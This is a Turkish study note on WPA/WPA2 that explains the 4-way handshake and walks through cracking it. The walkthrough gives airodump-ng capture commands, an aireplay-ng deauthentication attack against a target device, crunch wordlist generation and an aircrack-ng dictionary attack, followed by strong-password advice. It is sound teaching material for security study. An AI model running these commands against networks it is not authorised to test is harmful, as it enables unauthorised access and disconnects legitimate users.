---
baslik: "WPA / WPA2"
etiketler: [kavram, wpa, wpa2, sifreleme, wifi, guvenlik, handshake]
kategori: kavram
olusturulma: 2026-04-08
guncelleme: 2026-04-08
kaynak_sayisi: 3
ilgili_kaynaklar: [52 WPA Nasıl Çalışır.txt, 53 Handshake Yakalamak.txt, 54 WPA Kırmak.txt]
---

# WPA / WPA2 (Wi-Fi Protected Access)

**WPA/WPA2**, [[wep|WEP]]'in açıklarını kapatan modern kablosuz ağ şifreleme protokolleridir. Her paket geçici bir anahtar ile şifrelenir ve [[wep|WEP'teki]] IV zafiyeti bulunmaz.

## WEP'ten Farkları

- Her paket benzersiz geçici anahtarla şifrelenir
- IV'ler açık metin olarak gönderilmez
- Paket toplama ile kırılamaz — milyonlarca paket bile işe yaramaz
- Kırma yöntemi: **Handshake + Wordlist**

## Handshake (El Sıkışması)

Bir cihaz WPA ağına bağlanırken **4-yollu el sıkışması (4-way handshake)** gerçekleşir:
1. Modem → Cihaz: Challenge gönderir
2. Cihaz → Modem: Parolayla şifrelenmiş yanıt
3. Modem → Cihaz: Onay
4. Cihaz → Modem: Onay tamamlama

Bu handshake yakalanırsa, doğru parolayı bulmak için wordlist ile deneme yapılabilir. Handshake'in **içinde parola açık haliyle yoktur** — sadece doğru parola verildiğinde eşleşme sağlanır.

## Kırma Süreci

### 1. Handshake Yakalama

```bash
# Monitor moda geç
airmon-ng start wlan0

# Hedefe özel dinleme başlat
airodump-ng --bssid <MAC> --channel <CH> --write handshake wlan0mon

# Handshake yakalanmadıysa → kısa deauth saldırısı yap
aireplay-ng --deauth 5 -a <modem_MAC> -c <hedef_MAC> wlan0mon
# Cihaz düşer → tekrar bağlanır → handshake yakalanır
```

Handshake yakalandığında aerodump ekranında `WPA handshake: <MAC>` mesajı görünür.

### 2. Wordlist Oluşturma (Crunch)

```bash
# 8-9 haneli, sadece xy123 içeren kombinasyonlar
crunch 8 9 xy123 -o wordlist.txt

# Daha geniş aralık
crunch 8 12 abcdefghijklmnopqrstuvwxyz0123456789 -o wordlist.txt
```

> **Uyarı:** Geniş karakter seti ve uzun parola → terabaytlarca dosya + günlerce süre.

### 3. Aircrack ile Kırma

```bash
aircrack-ng handshake-01.cap -w wordlist.txt
```

## Güçlü Parola = Güvenli Ağ

WPA kırma **garanti değildir** — wordlist'te parola yoksa bulunamaz. Güvenli parola kuralları:

- En az 12+ karakter
- Büyük/küçük harf, rakam, özel karakter karışımı
- Sözlükte bulunmayan rastgele kombinasyonlar
- Kişisel bilgiler (isim, doğum tarihi) kullanmayın

## Hazır Wordlist'ler

[[kali-linux|Kali Linux]]'de `/usr/share/wordlists/` altında hazır listeler bulunur (ör. `rockyou.txt`).

## İlgili Sayfalar

- [[wep]] — WPA'nın yerini aldığı eski protokol
- [[aircrack-ng]] — Handshake kırma aracı
- [[deauth-saldirisi]] — Handshake yakalamak için kullanılır
- [[monitor-modu]] — Handshake yakalamak için gerekli mod
